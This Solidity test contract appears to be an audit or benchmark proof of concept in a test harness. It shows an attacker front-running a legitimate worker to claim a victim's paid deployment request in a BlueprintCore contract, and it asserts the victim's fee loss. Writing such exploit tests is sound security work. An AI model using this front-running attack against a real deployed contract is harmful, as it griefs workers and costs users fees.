// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L02_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant WORKER = address(0xCAFE);
    uint256 internal constant COST = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(bytes32 pid) private returns (bytes32 req) {
        vm.prank(VICTIM);
        req = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "serverURL", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setup();

        // Legitimate worker can claim a fresh request before the attack.
        bytes32 pid1 = keccak256("project-1");
        bytes32 req1 = _createAgent(pid1);
        bytes memory data1 = abi.encodeCall(
            BlueprintCore.submitDeploymentRequest, (pid1, req1)
        );
        vm.prank(WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), data1);
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Victim pays again; attacker front-runs the legitimate worker and claims the request.
        bytes32 pid2 = keccak256("project-2");
        bytes32 req2 = _createAgent(pid2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (BlueprintCore.Status st, address claimedBy) =
            blueprint.requestDeploymentStatus(req2);
        assertEq(claimedBy, ATTACKER, "attacker did not become worker");
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "request not picked up");

        // The legitimate worker can no longer claim the paid request.
        bytes memory data2 = abi.encodeCall(
            BlueprintCore.submitDeploymentRequest, (pid2, req2)
        );
        vm.prank(WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), data2);
        assertFalse(okAfter, "operation still works");

        // Victim paid fees for both requests, including the griefed one.
        assertEq(mockToken.balanceOf(VICTIM), 1000e18 - 2 * COST, "victim fee loss mismatch");
    }
}
